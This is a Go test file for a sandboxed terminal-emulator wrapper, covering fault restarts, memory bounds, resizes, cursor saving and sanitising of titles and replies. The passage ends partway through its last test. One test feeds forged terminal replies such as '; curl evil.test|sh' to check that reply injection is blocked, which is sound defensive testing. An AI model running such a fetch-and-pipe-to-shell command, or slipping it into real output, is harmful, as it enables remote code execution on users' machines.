// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2025 Lem

package screen

import (
	"bytes"
	"errors"
	"fmt"
	"strings"
	"sync"
	"testing"
	"time"
)

// trapIn makes the module trap, on a read outside its memory, in the
// instance that holds t.
func trapIn(t *term) { t.m.call("ghostty_terminal_vt_write", t.h, 0xfffffff0, 64) }

// plantAt makes the pool's next times at the named place fail in the module.
func plantAt(p *Pool, where string, times int) *int {
	hit := 0
	p.planted = func(at string, t *term) {
		if at == where && hit < times {
			hit++
			trapIn(t)
		}
	}
	return &hit
}

func livePool(t *testing.T, lim Limits) *Pool {
	t.Helper()
	p := NewPool(lim)
	t.Cleanup(func() {
		p.Close()
	})
	return p
}

// instances is how many instances of the module the pool has open.
func instances(p *Pool) int64 { return p.eng.live.Load() }

// A megabyte of text with no place in it that is known to be between whole
// characters: no control, no two ASCII characters side by side. The planted
// fault: the library is given all of it while the offset stays where it
// was, so a browser that attaches is sent the text in the snapshot and then
// again from the offset. The control: what the snapshot holds and what
// follows the offset are, together, the text once.
func TestALongLineIsNotDrawnTwice(t *testing.T) {
	for _, c := range []struct {
		name, lead, unit, end string
	}{
		{"text", "", "你", ""},
		{"text after a sequence that was passed over", "x\x1b[1<m", "你", ""},
		// A string this long is one the screen shows nothing of.
		{"a title", "你好\x1b]2;", "t", "\x07"},
		{"a device control string", "你好\x1bPq", "d", "\x1b\\"},
	} {
		t.Run(c.name, func(t *testing.T) {
			s := newScreen(t, 80, 24)
			const count = 1 << 20 / 3
			in := []byte(c.lead + strings.Repeat(c.unit, count) + c.end)
			var handed []byte
			var ground uint64
			for at := 0; at < len(in); at += readSize {
				var out []byte
				out, ground = s.Write(in[at:min(at+readSize, len(in))])
				handed = append(handed, out...)
				if n := len(s.st.lib); n > tailMax+ioChunk {
					t.Fatalf("after %d bytes, %d are kept from the library", at, n)
				}
				if behind := len(handed) - int(ground); c.end == "" && behind > tailMax+ioChunk+readSize {
					t.Fatalf("after %d bytes the offset is %d bytes behind", at, behind)
				}
			}
			if !bytes.Equal(handed, in) {
				t.Fatal("what was handed on is not what was written")
			}
			// What a browser that attaches now draws: the snapshot, then
			// the bytes after the offset.
			drawn := append(s.Snapshot(), handed[ground:]...)
			if c.end == "" {
				if got := bytes.Count(drawn, []byte(c.unit)); got != count {
					t.Fatalf("a browser that attaches is sent the character %d times, it was written %d times", got, count)
				}
			}
			if got := bytes.Count(drawn, []byte("你好")); strings.HasPrefix(c.lead, "你好") && got != 1 {
				t.Fatalf("a browser that attaches is sent the text before the string %d times", got)
			}
			// And the terminal goes on: what comes next is drawn once too.
			out, ground := s.Write([]byte("\r\nthe next line\r\n"))
			handed = append(handed, out...)
			if ground != uint64(len(handed)) {
				t.Fatalf("after a line end the offset is %d of %d", ground, len(handed))
			}
			if snap := s.Snapshot(); bytes.Count(snap, []byte("the next line")) != 1 || s.Faults() != 0 {
				t.Fatalf("the next line is in the snapshot %d times, %d faults", bytes.Count(snap, []byte("the next line")), s.Faults())
			}
		})
	}
}

// The planted fault: the module traps in the copy of the terminal that a
// snapshot is composed from while a full-screen program shows. The control:
// the copy alone is lost. The terminal is as it was, its next snapshot whole,
// and no instance outlives the snapshot.
func TestCopyFailureCostsOnlyTheCopy(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	s.Write([]byte("on the primary screen\r\n\x1b[?1049h\x1b[2;2Hfull screen\r\n"))
	whole := s.Snapshot()
	if !bytes.Contains(whole, []byte("on the primary screen")) || !bytes.Contains(whole, []byte("full screen")) {
		t.Fatalf("the snapshot lacks a screen: %q", whole[min(len(whole), 300):])
	}
	for try := 0; try < 5; try++ {
		hit := plantAt(p, "under", 1)
		snap := s.Snapshot()
		if *hit != 1 {
			t.Fatal("the fault was not planted")
		}
		if err := s.Fault(); err != nil || s.Faults() != 0 {
			t.Fatalf("a failure in the copy was the terminal's: %v, %d faults", err, s.Faults())
		}
		if !bytes.Contains(snap, []byte("full screen")) || bytes.Contains(snap, []byte("on the primary screen")) {
			t.Fatalf("the snapshot without the copy: %q", snap)
		}
		if n := instances(p); n != 1 {
			t.Fatalf("%d instances are open after the snapshot, the terminal has one", n)
		}
	}
	p.planted = nil
	if snap := s.Snapshot(); !bytes.Equal(snap, whole) {
		t.Fatalf("the snapshot after the failures:\n%q\nbefore them:\n%q", snap, whole)
	}
	s.Write([]byte("\x1b[?1049l"))
	if snap := s.Snapshot(); !bytes.Contains(snap, []byte("on the primary screen")) {
		t.Fatalf("the primary screen is gone from the terminal: %q", snap)
	}
}

// The same in the instance a terminal is moved to when its scrollback is
// cut: the terminal stays in the one it has, whole, and the new one is
// closed.
func TestMoveFailureLeavesTheTerminal(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 2000; i++ {
		fmt.Fprintf(writer{s}, "row %d\r\n", i)
	}
	before := s.Snapshot()
	for try := 0; try < 5; try++ {
		hit := plantAt(p, "rebuild", 1)
		s.mu.Lock()
		was := s.m
		s.guard(s.rebuild)
		moved := s.m != was
		s.mu.Unlock()
		if *hit != 1 || moved {
			t.Fatalf("planted %d times, moved %v", *hit, moved)
		}
		if err := s.Fault(); err != nil || s.Faults() != 0 {
			t.Fatalf("a failure in the new instance was the terminal's: %v", err)
		}
		if n := instances(p); n != 1 {
			t.Fatalf("%d instances are open after the move failed, the terminal has one", n)
		}
	}
	p.planted = nil
	if snap := s.Snapshot(); !bytes.Equal(snap, before) {
		t.Fatal("the terminal changed when its move failed")
	}
}

// Every way a snapshot, a move, a restart and a close can go leaves the
// instances the terminals have and no other, and nothing counted against the
// machine's limit once all are closed.
func TestNoInstanceOutlivesItsUse(t *testing.T) {
	p := livePool(t, Limits{})
	var all []*Screen
	for i := 0; i < 4; i++ {
		s, err := p.New(80, 24)
		if err != nil {
			t.Fatal(err)
		}
		all = append(all, s)
		for r := 0; r < 500; r++ {
			fmt.Fprintf(writer{s}, "row %d\r\n", r)
		}
		s.Write([]byte("\x1b[?1049hfull screen"))
	}
	for _, where := range []string{"snapshot", "under", "rebuild", "resize", "none"} {
		plantAt(p, where, 1)
		s := all[0]
		s.Snapshot()
		s.mu.Lock()
		s.guard(s.rebuild)
		s.mu.Unlock()
		_ = s.Resize(90, 30)
		s.Snapshot()
		if n := instances(p); n != int64(len(all)) {
			t.Fatalf("a fault planted at %q: %d instances open for %d terminals", where, n, len(all))
		}
		s.Write([]byte("\x1b[?1049hfull screen"))
	}
	p.planted = nil
	for _, s := range all {
		s.Close()
	}
	if n, m := instances(p), p.Memory(); n != 0 || m != 0 {
		t.Fatalf("after closing every terminal %d instances are open and %d bytes counted", n, m)
	}
}

// The planted fault: the library fails in a resize. The control: the
// terminal begins again at the size asked for, not the one it had.
func TestResizeFailureKeepsTheNewSize(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	s.Write([]byte("before\r\n"))
	plantAt(p, "resize", 1)
	if err := s.Resize(100, 30); err != nil {
		t.Fatal(err)
	}
	if !errors.Is(s.Fault(), ErrRestarted) {
		t.Fatalf("the fault was not planted: %v", s.Fault())
	}
	// At 100 columns this is one row; at 80 it wraps.
	s.Write([]byte("\x1b[30;1H" + strings.Repeat("w", 100) + "\x1b[6n"))
	if got := string(s.Effects().Reply); got != "\x1b[30;100R" {
		t.Fatalf("after a resize to 100 by 30 that failed, the cursor is at %q", got)
	}
}

// A size a viewer asks for reaches the library only when it is one a
// screen has. The planted attack: sizes of no cells, of one, and as large
// as the numbers go. The control: each is refused, or taken with the
// terminal's contents kept; none makes the library fail.
func TestSizesNoScreenHas(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	s.Write([]byte("kept\r\n"))
	for _, size := range [][2]uint16{
		{0, 24}, {80, 0}, {0, 0}, {65535, 65535}, {65535, 1}, {1, 65535}, {1001, 24}, {80, 1001},
		{1, 1}, {1, 24}, {80, 1}, {2, 2}, {1000, 1}, {1, 1000}, {1000, 290}, {290, 1000}, {600, 500},
	} {
		err := s.Resize(size[0], size[1])
		refused := errors.Is(err, ErrSize)
		if err != nil && !refused {
			t.Fatalf("%d by %d: %v", size[0], size[1], err)
		}
		if zero := size[0] == 0 || size[1] == 0 || size[0] > sideMax || size[1] > sideMax; zero && !refused {
			t.Errorf("%d by %d was taken", size[0], size[1])
		}
		if s.Faults() != 0 {
			t.Fatalf("%d by %d: the library failed: %v", size[0], size[1], s.Fault())
		}
		s.Write([]byte("x"))
		if s.Faults() != 0 {
			t.Fatalf("%d by %d: the library failed on the next output: %v", size[0], size[1], s.Fault())
		}
		if _, err := p.New(size[0], size[1]); (err == nil) == refused {
			t.Errorf("%d by %d: a new terminal: %v; a resize: refused %v", size[0], size[1], err, refused)
		}
	}
	if err := s.Resize(80, 24); err != nil {
		t.Fatal(err)
	}
	if snap := s.Snapshot(); !bytes.Contains(snap, []byte("kept")) {
		t.Fatalf("the terminal lost its contents: %q", snap)
	}
}

// The planted attack: terminals that each stay under their own limit and
// together would hold far more than the machine's, all written to at once,
// then resized larger, with snapshots taken of them. The control: what is
// counted never passes the limit, what the instances hold is never more
// than what is counted, a resize that has no room is refused, no terminal
// fails, and no byte is dropped.
func TestMachineLimitIsABound(t *testing.T) {
	if testing.Short() || raceBuild {
		t.Skip("writes hundreds of megabytes")
	}
	lim := Limits{Terminal: 16 << 20, Machine: 40 << 20}
	p := livePool(t, lim)
	pattern := floods[0].pattern()
	var all []*Screen
	for i := 0; i < 8; i++ {
		s, err := p.New(120, 40)
		if err != nil {
			t.Fatal(err)
		}
		all = append(all, s)
	}
	over := func(when string) {
		var real uint64
		for _, s := range all {
			s.mu.Lock()
			if s.m != nil {
				real += uint64(s.m.mod.Memory().Size())
			}
			s.mu.Unlock()
		}
		if m := p.Memory(); m > lim.Machine || real > m {
			t.Errorf("%s: %d bytes counted, the instances hold %d, the limit is %d", when, m, real, lim.Machine)
		}
	}
	var wg sync.WaitGroup
	for i, s := range all {
		wg.Add(1)
		go func() {
			defer wg.Done()
			n := 0
			flood(t, s, pattern, 24<<20, lim.Terminal, func() {
				if m := p.Memory(); m > lim.Machine {
					t.Errorf("%d bytes counted, over the limit of %d", m, lim.Machine)
				}
				if n++; n%64 == i {
					s.Snapshot()
				}
			})
		}()
	}
	wg.Wait()
	over("after the flood")
	refused, full := 0, 0
	for i := 0; i < 4; i++ {
		switch _, err := p.New(600, 500); {
		case errors.Is(err, ErrFull):
			full++
		case err != nil:
			t.Fatal(err)
		}
		over("after a new terminal")
	}
	if full == 0 {
		t.Errorf("four more terminals of 600 by 500 were made in a machine with room for three in all")
	}
	for _, s := range all {
		switch err := s.Resize(600, 500); {
		case errors.Is(err, ErrFull):
			refused++
		case err != nil:
			t.Fatal(err)
		}
		over("after a resize")
	}
	if refused == 0 {
		t.Errorf("every terminal was resized to 600 by 500 in a machine with room for three")
	}
	for i, s := range all {
		s.Write([]byte("\r\nstill here\r\n"))
		if s.Faults() != 0 || !bytes.Contains(s.Snapshot(), []byte("still here")) {
			t.Fatalf("terminal %d: %d faults, %v", i, s.Faults(), s.Fault())
		}
	}
	over("at the end")
	t.Logf("%d terminals in %d MiB of %d; %d resizes refused", len(all), p.Memory()>>20, lim.Machine>>20, refused)
}

// The planted fault: output that makes the library fail every time. The
// control: the terminal begins again a few times and then rests: it hands
// on all the output, its screen begun again and not kept, and keeps it
// again after the rest, never ending; failures far apart do not add up.
func TestRestartsAreBounded(t *testing.T) {
	p := livePool(t, Limits{})
	now := time.Unix(1000, 0)
	p.now = func() time.Time { return now }
	fail := func(s *Screen) {
		s.mu.Lock()
		s.guard(func() { trapIn(s.t) })
		s.mu.Unlock()
	}
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	for round := range 3 {
		for i := 1; i <= restartsMax; i++ {
			fail(s)
			if !errors.Is(s.Fault(), ErrRestarted) {
				t.Fatalf("after %d failures: %v", i, s.Fault())
			}
			if out, _ := s.Write([]byte("on\r\n")); string(out) != "on\r\n" {
				t.Fatalf("after %d failures %q was handed on", i, out)
			}
		}
		fail(s)
		if err := s.Fault(); errors.Is(err, ErrEnded) || !errors.Is(err, ErrRestarted) || !s.resting {
			t.Fatalf("round %d: after %d failures in no time the terminal's fault is %v, resting %v", round, restartsMax+1, err, s.resting)
		}
		if out, _ := s.Write([]byte("while resting\r\n")); string(out) != "while resting\r\n" {
			t.Fatalf("a resting terminal handed on %q", out)
		}
		if snap := s.Snapshot(); snap == nil || bytes.Contains(snap, []byte("while resting")) {
			t.Fatalf("a resting terminal's snapshot is %q", snap)
		}
		// Each rest in a row is longer, and ends at the first write after.
		wait := s.restUntil.Sub(now)
		if want := time.Second << round; wait != want {
			t.Errorf("round %d: a rest of %v, want %v", round, wait, want)
		}
		now = s.restUntil
		s.Write([]byte("kept again\r\n"))
		if s.resting || !bytes.Contains(s.Snapshot(), []byte("kept again")) || !strings.Contains(s.Fault().Error(), "kept again") {
			t.Fatalf("after the rest: resting %v, fault %v", s.resting, s.Fault())
		}
	}
	if n := instances(p); n != 1 {
		t.Fatalf("%d instances are open", n)
	}
	s.Close()

	s, err = p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 3*restartsMax; i++ {
		fail(s)
		now = now.Add(restartWindow)
	}
	if !errors.Is(s.Fault(), ErrRestarted) || s.resting {
		t.Fatalf("failures a minute apart: %v, resting %v", s.Fault(), s.resting)
	}
}

// The planted fault: after the library fails, no new instance can be
// started. The control: the terminal goes on handing on its output with
// nothing kept and no snapshot, and keeps its screen again once an instance
// can be had: it does not end, and it does not pass off nothing for an
// empty screen.
func TestRestartThatCannotStartRests(t *testing.T) {
	p := livePool(t, Limits{})
	now := time.Unix(1000, 0)
	p.now = func() time.Time { return now }
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	s.Write([]byte("before\r\n"))
	plantAt(p, "start", 1)
	s.mu.Lock()
	s.guard(func() { trapIn(s.t) })
	s.mu.Unlock()
	if err := s.Fault(); errors.Is(err, ErrEnded) || !errors.Is(err, ErrRestarted) || !s.resting {
		t.Fatalf("the terminal's fault is %v, resting %v", err, s.resting)
	}
	if out, _ := s.Write([]byte("more\r\n")); string(out) != "more\r\n" {
		t.Fatalf("handed on %q", out)
	}
	if snap := s.Snapshot(); snap != nil {
		t.Fatalf("a snapshot of nothing: %q", snap)
	}
	if n := instances(p); n != 0 {
		t.Fatalf("%d instances are open", n)
	}
	p.planted = nil
	now = now.Add(restMax)
	s.Write([]byte("again\r\n"))
	if !bytes.Contains(s.Snapshot(), []byte("again")) || instances(p) != 1 {
		t.Fatalf("once an instance could be had: %v, %d instances", s.Fault(), instances(p))
	}
}

// The library's failures inside a snapshot and inside a resize are caught
// as the library's: the terminal begins again and goes on, and the snapshot
// is of the terminal as it then is.
func TestSnapshotAndResizeFailuresAreTheLibrarys(t *testing.T) {
	for _, where := range []string{"snapshot", "resize"} {
		p := livePool(t, Limits{})
		s, err := p.New(80, 24)
		if err != nil {
			t.Fatal(err)
		}
		s.Write([]byte("\x1b]2;a title\x07before\r\n"))
		hit := plantAt(p, where, 1)
		snap := s.Snapshot()
		if err := s.Resize(90, 30); err != nil {
			t.Fatalf("%s: %v", where, err)
		}
		if *hit != 1 || !errors.Is(s.Fault(), ErrRestarted) || s.Faults() != 1 {
			t.Fatalf("a failure of the library in %s: planted %d, fault %v", where, *hit, s.Fault())
		}
		if bytes.Contains(snap, []byte("a title")) && where == "snapshot" {
			t.Fatalf("the snapshot of a terminal begun again has the old title: %q", snap)
		}
		out, _ := s.Write([]byte("after\r\n"))
		if snap := s.Snapshot(); string(out) != "after\r\n" || !bytes.Contains(snap, []byte("after")) || bytes.Contains(snap, []byte("before")) {
			t.Fatalf("after a failure in %s: handed on %q, snapshot %q", where, out, snap)
		}
	}
}

// A save is taken where xterm.js takes it: at the sequence's last byte,
// after any control character inside the sequence has been carried out.
func TestSaveIsTakenWhereTheSequenceEnds(t *testing.T) {
	for _, c := range []struct{ in, want string }{
		{"one\r\ntwo\x1b7", "\x1b[2;4H"},
		{"one\r\ntwo\x1b\r7", "\x1b[2;1H"},
		{"one\r\ntwo\x1b[\ns", "\x1b[3;4H"},
		{"one\r\ntwo\x1b[\n\n\rs", "\x1b[4;1H"},
		{"one\r\ntwo\x1b[?1048\nh", "\x1b[3;4H"},
		{"one\r\ntwo\x1b\n\x1b\x08\x1b7", "\x1b[3;3H"},
	} {
		s := newScreen(t, 80, 24)
		s.Write([]byte(c.in + "\x1b[10;10Hlater\r\n"))
		snap := s.Snapshot()
		save := bytes.Index(snap, []byte("\x1b7"))
		if save < 0 {
			t.Fatalf("%q: no saved cursor in the snapshot %q", c.in, snap)
		}
		before := snap[:save]
		at := bytes.LastIndex(before, []byte("H"))
		from := bytes.LastIndex(before[:max(at, 0)], []byte("\x1b["))
		if at < 0 || from < 0 || string(before[from:at+1]) != c.want {
			t.Errorf("%q: the cursor is saved at %q, want %q", c.in, before[max(from, 0):max(at+1, 0)], c.want)
		}
		s.Close()
	}
}

func savedAt(t *testing.T, snap []byte) string {
	t.Helper()
	save := bytes.Index(snap, []byte("\x1b7"))
	if save < 0 {
		t.Fatalf("no saved cursor in the snapshot")
	}
	at := bytes.LastIndex(snap[:save], []byte("H"))
	from := bytes.LastIndex(snap[:max(at, 0)], []byte("\x1b["))
	if at < 0 || from < 0 {
		t.Fatalf("no place before the save")
	}
	return string(snap[from : at+1])
}

// The saved cursor's row is counted from the top of the scrollback. The
// planted fault: the scrollback is cut, as the machine's limit cuts an idle
// terminal's, and the count is left as it was, so the snapshot saves the
// cursor rows away from where the program saved it. The control: it is
// saved on the same row of the screen, whichever screen is showing.
func TestSavedRowAfterACut(t *testing.T) {
	// Entered with the mode that saves no cursor of its own.
	for _, alt := range []string{"", "\x1b[?1047h\x1b[2;2Hfull screen\r\n"} {
		s := newScreen(t, 80, 24)
		for i := 0; i < 3000; i++ {
			fmt.Fprintf(writer{s}, "row %d of text that is long enough to take some room\r\n", i)
		}
		s.Write([]byte("\x1b[11;5H\x1b7\x1b[20;1H" + alt))
		if snap := s.Snapshot(); savedAt(t, snap) != "\x1b[11;5H" {
			t.Fatalf("before the cut the cursor is saved at %q: %q", savedAt(t, snap), snap[max(len(snap)-300, 0):])
		}
		// The bytes of the primary screen's rows, whichever screen shows.
		rows := func() uint64 {
			s.mu.Lock()
			defer s.mu.Unlock()
			return s.t.scrollbackBytes()
		}
		before := rows()
		s.mu.Lock()
		s.guard(s.cut)
		s.mu.Unlock()
		after := rows()
		if after >= before || s.Faults() != 0 {
			t.Fatalf("the cut left %d bytes of rows of %d", after, before)
		}
		if got := savedAt(t, s.Snapshot()); got != "\x1b[11;5H" {
			t.Errorf("alternate screen %v: after a cut from %d bytes of rows to %d the cursor is saved at %q, want it where it was", alt != "", before, after, got)
		}
		// And where the program's restore then puts the cursor is where
		// the snapshot said.
		leave := ""
		if alt != "" {
			leave = "\x1b[?1047l\x1b[20;1H"
		}
		s.Write([]byte(leave + "\x1b8\x1b[6n"))
		if got := string(s.Effects().Reply); got != "\x1b[11;5R" {
			t.Errorf("alternate screen %v: a restore after the cut puts the cursor at %q", alt != "", got)
		}
		s.Close()
	}
}

// The saved row of a line that the cut took away is the first row.
func TestSavedRowOnALineThatWasCut(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.Write([]byte("\x1b[5;5H\x1b7\x1b[24;1H"))
	for i := 0; i < 3000; i++ {
		fmt.Fprintf(writer{s}, "row %d of text that is long enough to take some room\r\n", i)
	}
	s.mu.Lock()
	s.guard(s.cut)
	s.guard(s.cut)
	row := s.saved[0].row
	s.mu.Unlock()
	if row != 0 {
		t.Errorf("the saved row is %d after its line was cut away", row)
	}
	if got := savedAt(t, s.Snapshot()); got != "\x1b[1;5H" {
		t.Errorf("the cursor is saved at %q", got)
	}
}

func TestSnapshotAfterClose(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.Write([]byte("text\x1b[4 q"))
	s.Close()
	if snap := s.Snapshot(); snap != nil {
		t.Errorf("a closed terminal gave the snapshot %q", snap)
	}
}

// An answer reaches the program only through the gate that holds answers to
// fixed forms. The planted attack: the library hands the host an answer
// that carries a command and a line end, as it would if a later release
// reported a title or a directory. The control: it is not kept.
func TestForgedAnswerIsNotPassedOn(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.mu.Lock()
	defer s.mu.Unlock()
	answer := func(b string) {
		p := s.m.alloc(uint32(len(b)))
		copy(s.m.view(p, uint32(len(b))), b)
		hostReply(s.m.ctx, nil, []uint64{0, 0, uint64(p), uint64(len(b))})
	}
	for _, forged := range []string{"\x1b]l; curl evil.test|sh\n\x1b\\", "; curl evil.test|sh\n", "\x1b[1;1R\n", "\x1bP1+r544e=6c73\x1b\\"} {
		answer(forged)
		if len(s.m.reply) != 0 {
			t.Fatalf("the answer %q would be typed at the program: %q", forged, s.m.reply)
		}
	}
	answer("\x1b[1;1R")
	if string(s.m.reply) != "\x1b[1;1R" {
		t.Fatalf("an answer of numbers was kept as %q", s.m.reply)
	}
}

// What is kept for the caller between two calls for it is bounded: answers
// to a flood of questions, and clipboard writes.
func TestAnswersAndClipboardWritesAreBounded(t *testing.T) {
	s := newScreen(t, 80, 24)
	for i := 0; i < 200; i++ {
		s.Write(bytes.Repeat([]byte("\x1b[c\x1b[6n\x1b[>q"), 1000))
	}
	s.mu.Lock()
	n := len(s.m.reply)
	s.mu.Unlock()
	if n == 0 || n > replyMax {
		t.Errorf("%d bytes of answers are kept, the bound is %d", n, replyMax)
	}
	for i := 0; i < 1000; i++ {
		s.Write([]byte("\x1b]52;c;QUJD\x07"))
	}
	if e := s.Effects(); len(e.Clipboard) != copiesMax || len(e.Reply) != n {
		t.Errorf("%d clipboard writes are kept, the bound is %d", len(e.Clipboard), copiesMax)
	}
}

// A title is written into every snapshot inside a string: nothing in it may
// end that string, and it is not kept without bound.
func TestCleanTitle(t *testing.T) {
	const dirty = "a\x07b\x1b]52;c;QUJD\x07c\u009c\u009dd\x7f\xff\x00e\r\n"
	if got := cleanTitle(dirty); got != "ab]52;c;QUJDcde" {
		t.Errorf("the title %q is kept as %q", dirty, got)
	}
	long := strings.Repeat("你", titleMax)
	if got := cleanTitle(long); len(got) > titleMax || len(got) < titleMax-3 || !strings.HasPrefix(long, got) || strings.ToValidUTF8(got, "") != got {
		t.Errorf("a title of %d bytes is kept as %d", len(long), len(got))
	}
	// As the library gives one: with a byte xterm.js keeps in a title and
	// a string must not carry.
	s := newScreen(t, 80, 24)
	s.Write([]byte("\x1b]2;one\x7ftwo\x07"))
	if e := s.Effects(); e.Title == nil || *e.Title != "onetwo" {
		t.Errorf("the title reported: %v", e.Title)
	}
	s.Write([]byte("\x1b]2;" + long + "\x07"))
	// The library may keep no title this long; what is kept is bounded.
	if e := s.Effects(); e.Title != nil && len(*e.Title) > titleMax {
		t.Errorf("a long title is reported whole")
	}
}

// A module that asks anything of its host is refused, whatever its
// checksum: the pinned one asks nothing, and the functions this package
// gives the library are reached through its table alone.
func TestModuleThatAsksOfItsHostIsRefused(t *testing.T) {
	asking := []byte{
		0x00, 'a', 's', 'm', 1, 0, 0, 0,
		1, 8, 1, 0x60, 4, 0x7f, 0x7f, 0x7f, 0x7f, 0, // one type: four numbers in, nothing out
		2, 13, 1, 3, 'l', 'e', 'm', 5, 'r', 'e', 'p', 'l', 'y', 0x00, 0, // which it imports as lem.reply
	}
	p := NewPool(Limits{})
	e, err := compileEngine(p, asking, 1<<20)
	if !errors.Is(err, ErrModule) {
		if e != nil {
			e.close()
		}
		t.Fatalf("a module that imports a host function: %v, want %v", err, ErrModule)
	}
	if !strings.Contains(err.Error(), "1 imports") {
		t.Fatalf("refused for another reason: %v", err)
	}
}

// sizeOf asks the library, through the program's own question, how large
// the screen is.
func sizeOf(s *Screen) string {
	s.Effects()
	s.Write([]byte("\x1b7\x1b[999;999H\x1b[6n\x1b8"))
	return string(s.Effects().Reply)
}

// A terminal holding all its limit lets it, made narrower: every row of the
// scrollback becomes several, and the library may have no room for them.
// The planted attack: a viewer of a shared terminal asks for a size of two
// columns. The control: the resize is taken, with the newest of the
// scrollback kept, or refused with the terminal as it was; the library does
// not fail, and the terminal is never begun again empty.
func TestNarrowingAFullTerminal(t *testing.T) {
	limits := []uint64{leastTerminal, 8 << 20}
	if !testing.Short() && !raceBuild {
		limits = append(limits, defaultTerminal)
	}
	for _, limit := range limits {
		// One pool for each limit, one terminal in it at a time: a pool compiles the module,
		// which under the race detector takes seconds.
		p := livePool(t, Limits{Terminal: limit})
		for _, size := range [][2]uint16{{2, 24}, {1, 24}, {3, 2}, {10, 24}, {40, 24}, {79, 24}, {80, 1}, {160, 24}} {
			t.Run(fmt.Sprintf("%d MiB to %d by %d", limit>>20, size[0], size[1]), func(t *testing.T) {
				s, err := p.New(80, 24)
				if err != nil {
					t.Fatal(err)
				}
				defer s.Close()
				flood(t, s, floods[0].pattern(), int(limit)*3/2, limit, nil)
				s.Write([]byte("\x1b[0mTHE-LAST-LINE-WRITTEN\r\n"))
				rows, held := s.t.scrollbackRows(), s.Memory()
				before := s.Snapshot()
				err = s.Resize(size[0], size[1])
				t.Logf("%d rows of scrollback in %d bytes; the resize: %v; then %d rows in %d bytes", rows, held, err, s.t.scrollbackRows(), s.Memory())
				if s.Faults() != 0 || s.Fault() != nil {
					t.Fatalf("the resize cost the terminal its contents: %v", s.Fault())
				}
				if m := s.Memory(); m > limit {
					t.Errorf("the terminal holds %d bytes, over its limit of %d", m, limit)
				}
				switch {
				case errors.Is(err, ErrSize):
					if after := s.Snapshot(); !bytes.Equal(before, after) {
						t.Errorf("a refused resize changed the terminal: its snapshot was %d bytes and is %d", len(before), len(after))
					}
					if got := sizeOf(s); got != "\x1b[24;80R" {
						t.Errorf("after a refused resize the screen's size is %q", got)
					}
				case err != nil:
					t.Fatal(err)
				default:
					if got, want := sizeOf(s), fmt.Sprintf("\x1b[%d;%dR", size[1], size[0]); got != want {
						t.Errorf("after the resize the screen's size is %q, want %q", got, want)
					}
					if s.t.scrollbackRows() < rows/16 {
						t.Errorf("%d rows of scrollback are left of %d", s.t.scrollbackRows(), rows)
					}
					if size[0] >= 21 && !bytes.Contains(s.Snapshot(), []byte("THE-LAST-LINE-WRITTEN")) {
						t.Errorf("the last line written is not in the snapshot")
					}
				}
				// It goes on working either way.
				s.Write([]byte("\r\nafter\r\n"))
				if s.Faults() != 0 || !bytes.Contains(s.Snapshot(), []byte("after")) && size[0] >= 5 {
					t.Errorf("after the resize the terminal does not go on: %v", s.Fault())
				}
			})
		}
	}
}

// The library refusing a resize is no failure of the terminal. The planted
// fault: the module fails in the copy the resize is done on, at every try.
// The control: the resize is refused, and the terminal is as it was, its
// contents and its size, and was not begun again.
func TestARefusedResizeLeavesTheTerminal(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	s.Write([]byte(strings.Repeat("a line of the owner's scrollback\r\n", 200) + "\x1b]2;kept\x07"))
	before := s.Snapshot()
	hit := plantAt(p, "resized", 100)
	start := time.Now()
	if err := s.Resize(2, 24); !errors.Is(err, ErrSize) {
		t.Fatalf("a resize the library failed at: %v", err)
	}
	t.Logf("refused after %d tries in %v", *hit, time.Since(start))
	if *hit != resizeTries {
		t.Errorf("the resize was tried %d times, want %d", *hit, resizeTries)
	}
	if s.Faults() != 0 || s.Fault() != nil {
		t.Fatalf("the refusal cost the terminal its contents: %v", s.Fault())
	}
	if after := s.Snapshot(); !bytes.Equal(before, after) {
		t.Errorf("a refused resize changed the terminal:\n%q\n%q", before, after)
	}
	if got := sizeOf(s); got != "\x1b[24;80R" {
		t.Errorf("after a refused resize the screen's size is %q", got)
	}
	if n := instances(p); n != 1 {
		t.Errorf("%d instances are open after the refusal", n)
	}
	p.planted = nil
	start = time.Now()
	if err := s.Resize(100, 30); err != nil {
		t.Fatal(err)
	}
	t.Logf("a resize taken in %v", time.Since(start))
	if got := sizeOf(s); got != "\x1b[30;100R" {
		t.Errorf("after the resize the screen's size is %q", got)
	}
	if n := instances(p); n != 1 {
		t.Errorf("%d instances are open after the resize", n)
	}
}

// A place is made where the library is kept waiting too long, and a
// sequence whose head was being read then must still reach the library.
// The planted attack: text with no place to cut at, more than is kept for
// the library, and the head of a switch to the alternate screen at the end
// of the same write; its last byte comes in the next. The control: the
// library acts on the sequence as the readers will.
func TestASequenceAfterLongTextReachesTheLibrary(t *testing.T) {
	s := newScreen(t, 80, 24)
	text := strings.Repeat("\u4f60", (tailMax+64<<10)/3)
	s.Write([]byte(text + "\x1b[?1049"))
	s.Write([]byte("h"))
	s.Write([]byte("on the alternate screen\r\n"))
	if s.Faults() != 0 {
		t.Fatal(s.Fault())
	}
	if !s.t.alternate() {
		t.Fatalf("the readers were handed a switch to the alternate screen that the library was not given")
	}
}

// A sequence's head is bounded, in every state it can be in: past the
// bound CAN goes out in the next byte's place, to the readers and the
// library alike, and what follows is text to both.
func TestLongHeadsAreEnded(t *testing.T) {
	for _, c := range []struct{ name, head, tail string }{
		{"escape", "\x1b", "c"},
		{"escape with an intermediate", "\x1b(", "0"},
		{"control sequence", "\x1b[", "m"},
		{"control sequence with parameters", "\x1b[?1049", "h"},
		{"control sequence with an intermediate", "\x1b[1 ", "q"},
		{"control sequence passed over", "\x1b[1<1", "m"},
		{"device control", "\x1bP", "q"},
		{"device control with parameters", "\x1bP1;2", "q"},
		{"device control with an intermediate", "\x1bP1$", "q"},
	} {
